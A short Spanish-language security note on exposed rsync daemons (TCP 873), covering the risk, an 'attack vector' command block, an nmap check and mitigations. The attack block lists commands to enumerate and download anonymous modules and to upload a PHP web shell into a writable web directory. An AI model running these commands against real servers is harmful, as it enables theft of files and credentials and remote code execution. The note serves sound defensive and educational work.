# Puerto 873 — rsync

## ¿Qué es?
`rsync` es una herramienta de sincronización de archivos muy popular en Linux. Cuando se ejecuta como daemon, escucha en el puerto TCP 873 y permite transferir archivos entre sistemas de forma eficiente.

## ¿Por qué es crítico?
- Si no está correctamente configurado, permite acceso anónimo (sin usuario ni contraseña)
- Un atacante puede listar y descargar cualquier archivo del servidor, incluyendo configs con credenciales
- También permite **escribir** archivos si el módulo está en modo `read only = false`

## Vector de ataque
```bash
# Listar módulos rsync disponibles sin autenticación
rsync rsync://192.168.1.x/

# Listar contenido de un módulo
rsync rsync://192.168.1.x/backup/

# Descargar archivos
rsync -av rsync://192.168.1.x/backup/ ./archivos_descargados/

# Si permite escritura, subir una shell
rsync shell.php rsync://192.168.1.x/web/uploads/
```

## ¿Cómo verificar si existe la brecha?
```bash
# Escanear con nmap
nmap -p 873 --script rsync-list-modules <ip_objetivo>
```
Si devuelve módulos sin solicitar credenciales, la brecha existe.

## Mitigación
- Requierir autenticación en todos los módulos rsync (`auth users` y `secrets file`)
- Usar `hosts allow` para restringir IPs permitidas
- Considerar reemplazar rsync daemon con rsync sobre SSH (puerto 22)
- Monitorear el servicio con fail2ban
